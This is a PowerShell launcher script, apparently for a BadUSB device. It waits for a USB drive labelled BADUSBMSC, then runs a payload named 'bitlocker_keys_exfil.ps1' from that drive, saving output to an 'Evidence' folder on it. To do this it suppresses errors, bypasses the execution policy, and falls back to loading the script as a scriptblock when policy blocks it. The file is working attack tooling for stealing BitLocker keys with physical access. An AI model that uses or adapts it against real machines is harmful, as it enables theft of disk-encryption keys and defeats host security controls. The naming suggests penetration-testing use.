# Plain-text launcher for BADUSBMSC payload execution (no -EncodedCommand).
$ErrorActionPreference='SilentlyContinue'
$s=@('bitlocker_keys_exfil.ps1', '01_bitlocker_keys.ps1');$d=$null;$r=$null
Write-Host 'Waiting up to 150s for BADUSBMSC...'
function Get-BadUsbDrive { try { $x = [IO.DriveInfo]::GetDrives() | Where-Object { $_.IsReady -and ($_.VolumeLabel + '').Trim() -eq 'BADUSBMSC' } | Select-Object -First 1; if ($x) { return $x.Name.TrimEnd('\') } } catch {}; try { $v = Get-Volume -FileSystemLabel 'BADUSBMSC' -ErrorAction SilentlyContinue | Select-Object -First 1; if ($v -and $v.DriveLetter) { return ([string]$v.DriveLetter).Trim().TrimEnd(':') + ':' } } catch {}; try { $w = Get-CimInstance Win32_LogicalDisk | Where-Object { $_.DeviceID -and (($_.VolumeName + '').Trim() -eq 'BADUSBMSC') } | Select-Object -First 1; if ($w) { return $w.DeviceID } } catch {}; return $null }
for ($i=0; $i -lt 150 -and -not $d; $i++) { $l = Get-BadUsbDrive; if ($l) { foreach ($n in $s) { foreach ($p in @(($l + '\payloads\' + $n), ($l + '\' + $n))) { if (Test-Path -LiteralPath $p) { $d = $p; $r = $l; break } }; if ($d) { break } } }; if (-not $d) { Start-Sleep -Seconds 1 } }
if (-not $d) { Write-Host 'FAIL: no BADUSBMSC payload. No host writes.'; Start-Sleep -Seconds 20; exit 2 }
try { Set-ExecutionPolicy Bypass -Scope Process -Force -ErrorAction SilentlyContinue } catch {}
$ErrorActionPreference='Stop'; try { & $d -EvidenceRoot ($r + '\Evidence') -ScriptPath $d } catch { if ($_.Exception.Message -match 'ExecutionPolicy|disabled|signed') { $ErrorActionPreference='SilentlyContinue'; & ([scriptblock]::Create((Get-Content -LiteralPath $d -Raw))) -EvidenceRoot ($r + '\Evidence') -ScriptPath $d } else { Write-Host ('FAIL: ' + $_.Exception.Message); Start-Sleep -Seconds 20; exit 1 } }
